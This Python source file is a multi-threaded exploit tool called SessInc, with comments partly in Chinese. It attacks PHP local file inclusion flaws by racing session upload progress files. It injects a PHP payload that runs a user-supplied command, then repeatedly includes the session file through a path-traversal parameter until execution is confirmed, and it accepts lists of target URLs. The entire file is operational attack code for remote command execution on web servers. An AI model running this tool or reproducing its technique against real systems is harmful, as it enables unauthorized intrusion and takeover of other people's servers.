import argparse
import threading
import tomllib
from copy import copy
from datetime import datetime
from importlib.metadata import PackageNotFoundError, version
from logging import DEBUG
from pathlib import Path
from typing import Iterator

import exploit_utils as exp
from exploit_utils.http import URL, ContentType, UploadFile
from requests import Timeout

import sessinc.reporter as reporter
from sessinc.config import SessincConfig, load_config

try:
    __version__ = version("sessinc")
except PackageNotFoundError:
    __version__ = "unkown"

banner = rf"""
               _
  ______ _____(_)_ _  __  v{__version__}
 (_-< -_|_-<_-< | ' \/ _|
 /__|___/__/__/_|_||_\__|
"""

http = exp.http.get_session(pool_size=25)
log = exp.log.get_logger()

config: SessincConfig = None  # type: ignore
event = threading.Event()


def get_args() -> argparse.Namespace:
    """获取命令行参数"""
    parser = exp.args.Parser()
    parser.add_argument(
        "--version",
        "-v",
        help="show program's version number and exit",
        action="version",
        version=f"SessInc v{__version__}",
    )
    # TODO: 补充 help
    parser.add_argument("--vuln-arg", "-va", help="")
    parser.add_argument("--vuln-field", "-vf", help="")
    parser.add_argument("--config", help="")
    parser.load_args(
        [
            exp.args.URL,
            exp.args.FILE,
            exp.args.DEBUG,
            exp.args.COMMAND({"default": ""}),
        ]
    )
    parser.add_argument("--no-report", help="no report", action="store_true")
    return parser.parse_args()


def upload(
    target: str,
    file: UploadFile,
    keyword: str,
):
    """文件上传线程"""
    payload = f"<?php echo md5({keyword});{config.session.command} ?>"

    while event.is_set():
        try:
            http.post(
                url=target,
                data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
                files={"file": file.to_tuple()},
            )
        except Timeout:
            log.warn(f"{target} - timeout (upload)")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"{target} - error (upload): {e}")
            event.clear()
            reporter.error.add(target)


def include(
    target: str,
    keyword: str,
    request_config: SessincConfig.Request,
):
    """文件包含线程"""
    # TODO: 限制最大次数
    keyword = exp.crypto.md5(keyword)

    while event.is_set():
        try:
            resp = http.request(
                method=request_config.method,
                url=target,
                params=request_config.params,
                headers=request_config.headers,
                cookies=request_config.cookies,
                data=request_config.data,
            )
            log.debug(f"include response <{resp.status_code}>:\n{resp.text}")
            if keyword in resp.text and event.is_set():
                event.clear()
                log.ok("session 文件包含成功")
                log.info(f"返回内容:\n{resp.text}")
                reporter.success.add(target)
        except Timeout:
            log.warn(f"{target} - timeout (include)")
            event.clear()
            reporter.timeout.add(target)
        except Exception as e:
            log.error(f"{target} - error (include): {e}")
            event.clear()
            reporter.error.add(target)


def attack(target: URL):
    log.info(f"start attack: {target}")

    sessid = exp.rand.rand_word(26)
    log.debug(f"generate PHPSESSID: {sessid}")

    http.cookies.set("PHPSESSID", sessid)

    include_path = (
        Path("../" * config.session.crossing_depth + config.session.save_path)
        / f"sess_{sessid}"
    ).as_posix()
    vuln_arg = config.vuln.arg
    request_config = copy(config.request)

    match config.vuln.field:
        case "params":
            request_config.params[vuln_arg] = include_path
        case "headers":
            request_config.headers[vuln_arg] = include_path
        case "cookies":
            request_config.cookies[vuln_arg] = include_path
        case "data":
            request_config.data[vuln_arg] = include_path

    keyword = exp.rand.rand_digits(3)
    upload_file = UploadFile(
        name=f"{exp.rand.rand_word(3)}",
        content=b"a" * 1024 * config.upload.size,
        type=ContentType.plain,
    )

    # 创建文件包含线程
    include_threads = exp.mt.create_threads(
        include,
        kwargs={
            "target": target.url,
            "keyword": keyword,
            "request_config": request_config,
        },
        n=config.include.threads,
    )
    # 创建文件上传线程
    upload_threads = exp.mt.create_threads(
        upload,
        kwargs={
            "target": target.root.url,
            "file": upload_file,
            "keyword": keyword,
        },
        n=config.upload.threads,
    )
    # 启动线程并等待结束
    event.set()
    (include_threads + upload_threads).run().join()


def main() -> None:
    args = get_args()
    exp.misc.show_banner(banner)

    if args.debug:
        log.set_level(DEBUG)

    if not args.vuln_arg and not args.config:
        log.error("`--vuln-arg` or `--config` is necessary")
        return

    _config = {"vuln": {}, "session": {}}
    if args.config:
        with open(args.config, "rb") as file:
            _config = tomllib.load(file)
    if args.vuln_arg:
        _config["vuln"]["arg"] = args.vuln_arg
    if args.vuln_field:
        _config["vuln"]["field"] = args.vuln_field
    if args.command:
        _config["session"]["command"] = args.command
    log.debug(f"{_config=}")

    config = load_config(_config)
    log.debug(f"{config=}")

    if not args.no_report:
        report_path: Path = Path(
            f"report_{datetime.now().strftime('%y-%m-%d_%H-%M-%S')}"
        )
        report_path.mkdir()
        reporter.set_save_path(report_path)
        exp.log.add_outputfile(report_path / "output.log")
        log.info(f"report will save at: {report_path}")
    else:
        reporter.close_all()

    exp.http.no_warn()

    if args.file:
        urls: Iterator[URL] = exp.fs.parse_lines_iter(args.file, parser=URL)
        for url in urls:
            attack(url)
    elif args.url:
        attack(URL(args.url))
    else:
        log.error("please enter target by `--url` or `--file`")
